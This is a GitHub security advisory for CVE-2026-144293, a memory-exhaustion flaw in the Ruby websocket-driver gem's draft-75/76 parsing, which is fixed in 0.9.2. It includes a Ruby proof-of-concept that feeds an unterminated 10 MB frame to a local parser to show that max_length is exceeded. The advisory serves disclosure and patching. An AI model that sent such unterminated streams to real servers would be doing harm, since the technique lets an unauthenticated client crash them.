---
id: "ghsa-q3c8-h5pg-2836"
title: "GHSA-q3c8-h5pg-2836: websocket-driver: Excessive memory use caused by draft-75/76 buffering"
aliases:
  - "GHSA-q3c8-h5pg-2836"
  - "CVE-2026-144293"
order: 79738795
ghsa:
  id: "GHSA-q3c8-h5pg-2836"
  severity: "HIGH"
  published: "2026-12-04T22:05:42Z"
  modified: "2026-12-04T22:05:42Z"
  ecosystems:
    - "RubyGems"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-770"
---

# GHSA-q3c8-h5pg-2836: websocket-driver: Excessive memory use caused by draft-75/76 buffering

| Field | Value |
| --- | --- |
| Advisory | GHSA-q3c8-h5pg-2836 |
| Aliases | CVE-2026-144293 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-04T22:05:42Z |
| Modified | 2026-12-04T22:05:42Z |
| Reviewed by GitHub | 2026-12-04T22:05:42Z |
| Published by NVD | 2026-12-03T18:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| RubyGems | websocket-driver | introduced 0, fixed 0.9.2 |  |

## Details

##### Summary

A server running `websocket-driver` can be made to buffer data in excess of `max_length` and potentially run out of memory by a client sending a non-terminated stream of message data.

##### Details

When configured using `allow_drafts: true`, the `websocket-driver` library continues to support legacy draft versions of the WebSocket protocol. These use delimited rather than length-prefixed frames; a frame is initiated by sending `00` and ended by sending `FF`. If a client sends `00` and then sends a long series of bytes, the server will buffer this data in excess of `max_length`, potentially causing it to run out of memory if the message is continued indefinitely.

This has been mitigated by properly enforcing the `max_length` limit at the point where the data is buffered. It can also be prevented by not setting the `allow_drafts` option.

##### Proof of concept

This script demonstrates how much data is buffered by a draft-75 parser on receipt of a very long unterminated message:

```rb
require 'bundler/setup'
require 'websocket/driver'

class Sock
  def write(_) ; end
end

d = WebSocket::Driver.server(Sock.new, :allow_drafts => true, :max_length => 1024)
d.on(:connect) { d.start }

# draft-75 handshake: NO Sec-WebSocket-Key/Version/Key1/Key2 -> Draft75 selected
d.parse(
  "GET / HTTP/1.1\r\n" +
  "Host: localhost\r\n" +
  "Upgrade: websocket\r\n" +
  "Connection: Upgrade\r\n" +
  "Origin: http://localhost\r\n" +
  "\r\n")

# One text frame: 0x00, then 10 MB of 0x41, NO terminating 0xFF, in one chunk.
N = 10 << 20
chunk = "\x00" + ("\x41" * (N + 1))
d.parse(chunk)

p d.instance_variable_get(:@delegate)
    .instance_variable_get(:@reader)
    .instance_variable_get(:@buffer).bytesize

p d.instance_variable_get(:@delegate)
    .instance_variable_get(:@buffer).size
```

On vulnerable versions this will print numbers far in excess of the configured `max_length`.

##### Impact

A server with `allow_drafts` enabled can be made to run out of memory and crash by an unauthenticated remote client sending a non-terminating stream of message data.

## References

- WEB: <https://github.com/faye/websocket-driver-ruby/security/advisories/GHSA-q3c8-h5pg-2836>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144293>
- WEB: <https://github.com/faye/websocket-driver-ruby/commit/5a0bd6f9cbaa800a3796aa974120ad8bdb38ab35>
- PACKAGE: <https://github.com/faye/websocket-driver-ruby>
- WEB: <https://github.com/faye/websocket-driver-ruby/releases/tag/0.9.2>
